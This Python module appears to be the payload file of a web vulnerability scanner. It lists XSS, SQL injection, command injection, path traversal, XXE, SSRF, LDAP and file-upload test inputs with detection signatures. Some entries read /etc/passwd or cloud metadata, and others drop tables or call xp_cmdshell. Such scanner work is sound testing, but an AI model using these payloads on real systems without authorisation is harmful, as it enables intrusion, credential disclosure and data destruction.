# ==================== XSS PAYLOADS ====================
# Marker string for XSS detection
XSS_TEST_MARKER = "AWSXSS2024TEST"

# Reflected XSS payloads (classic and modern)
XSS_PAYLOADS = [
    # Basic script tags
    f'<script>{XSS_TEST_MARKER}</script>',
    f'"><script>{XSS_TEST_MARKER}</script>',
    f"'><script>{XSS_TEST_MARKER}</script>",
    f"</script><script>{XSS_TEST_MARKER}</script>",
    
    # Event handlers
    f'<img src=x onerror={XSS_TEST_MARKER}>',
    f'<svg/onload={XSS_TEST_MARKER}>',
    f'<body onload={XSS_TEST_MARKER}>',
    f'"><img src=x onerror={XSS_TEST_MARKER}>',
    f"'><img src=x onerror={XSS_TEST_MARKER}>",
    
    # HTML5 tags
    f'<svg><script>{XSS_TEST_MARKER}</script></svg>',
    f'<iframe src="javascript:{XSS_TEST_MARKER}">',
    f'<embed src="javascript:{XSS_TEST_MARKER}">',
    f'<object data="javascript:{XSS_TEST_MARKER}">',
    
    # Encoded variants
    f'%3Cscript%3E{XSS_TEST_MARKER}%3C/script%3E',
    f'&lt;script&gt;{XSS_TEST_MARKER}&lt;/script&gt;',
    
    # JavaScript protocol
    f'javascript:{XSS_TEST_MARKER}',
    f'jAvAsCrIpT:{XSS_TEST_MARKER}',
    
    # DOM-based patterns
    f'<a href="javascript:{XSS_TEST_MARKER}">click</a>',
    f'"><a onmouseover={XSS_TEST_MARKER}>XSS</a>',
    
    # Filter bypass attempts
    f'<scr<script>ipt>{XSS_TEST_MARKER}</scr</script>ipt>',
    f'<<SCRIPT>{XSS_TEST_MARKER}//<</SCRIPT>',
    f'<IMG """><SCRIPT>{XSS_TEST_MARKER}</SCRIPT>">',
]

# ==================== SQL INJECTION PAYLOADS ====================

# Error-based SQLi payloads
SQLI_ERROR_PAYLOADS = [
    # Single and double quotes
    "'",
    '"',
    "\\",
    "`",
    
    # Boolean-based
    "' OR '1'='1",
    '" OR "1"="1',
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "' OR '1'='1' #",
    "admin' --",
    "admin' #",
    "admin'/*",
    
    # UNION-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT 1,2,3--",
    
    # Stacked queries
    "'; DROP TABLE users--",
    "'; EXEC xp_cmdshell('dir')--",
    
    # Parenthesis manipulation
    "))",
    "((",
    "'))",
    "')('",
    
    # MySQL specific
    "' AND 1=1--",
    "' AND 1=2--",
    "' ORDER BY 1--",
    "' ORDER BY 100--",
    
    # Advanced patterns
    "' AND (SELECT * FROM (SELECT(SLEEP(0)))a)--",
    "1' AND '1'='1",
    "1' AND '1'='2",
]

# Time-based blind SQLi payloads
SQLI_TIME_BASED_PAYLOADS = [
    # MySQL
    "' OR SLEEP(5)--",
    "' AND SLEEP(5)--",
    "1' AND SLEEP(5)--",
    "' OR IF(1=1,SLEEP(5),0)--",
    
    # PostgreSQL
    "' OR pg_sleep(5)--",
    "'; SELECT pg_sleep(5)--",
    
    # Microsoft SQL Server
    "' WAITFOR DELAY '0:0:5'--",
    "'; WAITFOR DELAY '0:0:5'--",
    "1'; WAITFOR DELAY '0:0:5'--",
    
    # Oracle
    "' AND DBMS_LOCK.SLEEP(5)--",
    "' OR DBMS_LOCK.SLEEP(5)--",
    
    # SQLite
    "' AND (SELECT CASE WHEN (1=1) THEN (SELECT 1 FROM (SELECT RANDOMBLOB(500000000)) WHERE 1) ELSE 0 END)--",
]

# Boolean-based blind SQLi payloads
SQLI_BOOLEAN_PAYLOADS = [
    ("' AND '1'='1", "' AND '1'='2"),  # True/False pair
    ("' OR '1'='1' --", "' OR '1'='2' --"),
    ("1' AND 1=1--", "1' AND 1=2--"),
]

# ==================== SQL ERROR SIGNATURES ====================
SQLI_ERROR_SIGNATURES = [
    # MySQL
    'you have an error in your sql syntax',
    'warning: mysql',
    'mysql_fetch',
    'mysql_num_rows',
    'mysql error',
    'supplied argument is not a valid mysql',
    
    # PostgreSQL
    'postgresql',
    'pg_query',
    'pg_exec',
    'unterminated quoted string',
    
    # Microsoft SQL Server
    'microsoft sql server',
    'odbc sql server driver',
    'sql server',
    'unclosed quotation mark',
    'incorrect syntax near',
    
    # Oracle
    'oracle error',
    'ora-',
    'oracle.jdbc',
    'quoted string not properly terminated',
    
    # Generic
    'sql syntax',
    'database error',
    'syntax error',
    'unexpected end of sql command',
    'warning: odbc',
    'microsoft jet database engine',
    'exception occurred',
    'invalid query',
    'sqlite',
    'sqlstate',
]

# ==================== COMMAND INJECTION PAYLOADS ====================
COMMAND_INJECTION_PAYLOADS = [
    # Unix/Linux
    "; ls",
    "| ls",
    "; cat /etc/passwd",
    "| cat /etc/passwd",
    "; id",
    "; whoami",
    "$(whoami)",
    "`whoami`",
    "&& whoami",
    "|| whoami",
    
    # Windows
    "& dir",
    "| dir",
    "; dir",
    "& type C:\\Windows\\win.ini",
    
    # Time-based detection
    "; sleep 5",
    "| sleep 5",
    "; ping -c 5 127.0.0.1",
    "& ping -n 5 127.0.0.1",
]

COMMAND_INJECTION_SIGNATURES = [
    'root:',  # /etc/passwd content
    'bin/bash',
    'uid=',
    'gid=',
    'windows',  # Windows directory listings
    'system32',
    'volume in drive',
]

# ==================== PATH TRAVERSAL PAYLOADS ====================
PATH_TRAVERSAL_PAYLOADS = [
    # Basic traversal
    "../../../etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    
    # Encoded variants
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    
    # Double encoding
    "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    
    # NULL byte injection
    "../../../etc/passwd%00",
    "..\\..\\..\\windows\\win.ini%00",
    
    # Absolute paths
    "/etc/passwd",
    "C:\\windows\\win.ini",
]

PATH_TRAVERSAL_SIGNATURES = [
    'root:',
    'for 16-bit app support',
    '[fonts]',
    '[extensions]',
]

# ==================== FILE UPLOAD PAYLOADS ====================
# Test file types for upload vulnerability testing
FILE_UPLOAD_TEST_CASES = [
    # Safe text file
    {
        'filename': 'test.txt',
        'content': 'AutoWebScanner - File Upload Test',
        'content_type': 'text/plain'
    },
    # PHP shell (for detection only, not execution)
    {
        'filename': 'shell.php',
        'content': '<?php echo "AWS_TEST"; ?>',
        'content_type': 'application/x-php'
    },
    # Double extension
    {
        'filename': 'image.jpg.php',
        'content': '<?php echo "AWS_TEST"; ?>',
        'content_type': 'image/jpeg'
    },
    # HTML with script
    {
        'filename': 'test.html',
        'content': f'<html><body><script>{XSS_TEST_MARKER}</script></body></html>',
        'content_type': 'text/html'
    },
]

# ==================== HEADER FUZZING ====================
# Common header injection payloads
HEADER_INJECTION_PAYLOADS = [
    "\r\nX-Injected: true",
    "\nX-Injected: true",
    "%0d%0aX-Injected: true",
]

# ==================== XXE PAYLOADS ====================
XXE_PAYLOADS = [
    '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>''',
    
    '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<foo>&xxe;</foo>''',
]

# ==================== SSRF PAYLOADS ====================
SSRF_PAYLOADS = [
    "http://localhost",
    "http://127.0.0.1",
    "http://127.0.0.1:80",
    "http://127.0.0.1:22",
    "http://169.254.169.254/latest/meta-data/",  # AWS metadata
    "file:///etc/passwd",
]

# ==================== LDAP INJECTION PAYLOADS ====================
LDAP_INJECTION_PAYLOADS = [
    "*",
    "*)(&",
    "*)(|(&",
    "admin)(&",
    "*)(|(cn=*",
]

# ==================== PAYLOAD HELPERS ====================
def get_payloads_by_type(vuln_type):
    """Get payloads for a specific vulnerability type"""
    payload_map = {
        'xss': XSS_PAYLOADS,
        'sqli_error': SQLI_ERROR_PAYLOADS,
        'sqli_time': SQLI_TIME_BASED_PAYLOADS,
        'sqli_boolean': SQLI_BOOLEAN_PAYLOADS,
        'command_injection': COMMAND_INJECTION_PAYLOADS,
        'path_traversal': PATH_TRAVERSAL_PAYLOADS,
        'file_upload': FILE_UPLOAD_TEST_CASES,
    }
    return payload_map.get(vuln_type, [])

def get_signatures_by_type(vuln_type):
    """Get detection signatures for a specific vulnerability type"""
    signature_map = {
        'sqli': SQLI_ERROR_SIGNATURES,
        'command_injection': COMMAND_INJECTION_SIGNATURES,
        'path_traversal': PATH_TRAVERSAL_SIGNATURES,
    }
    return signature_map.get(vuln_type, [])
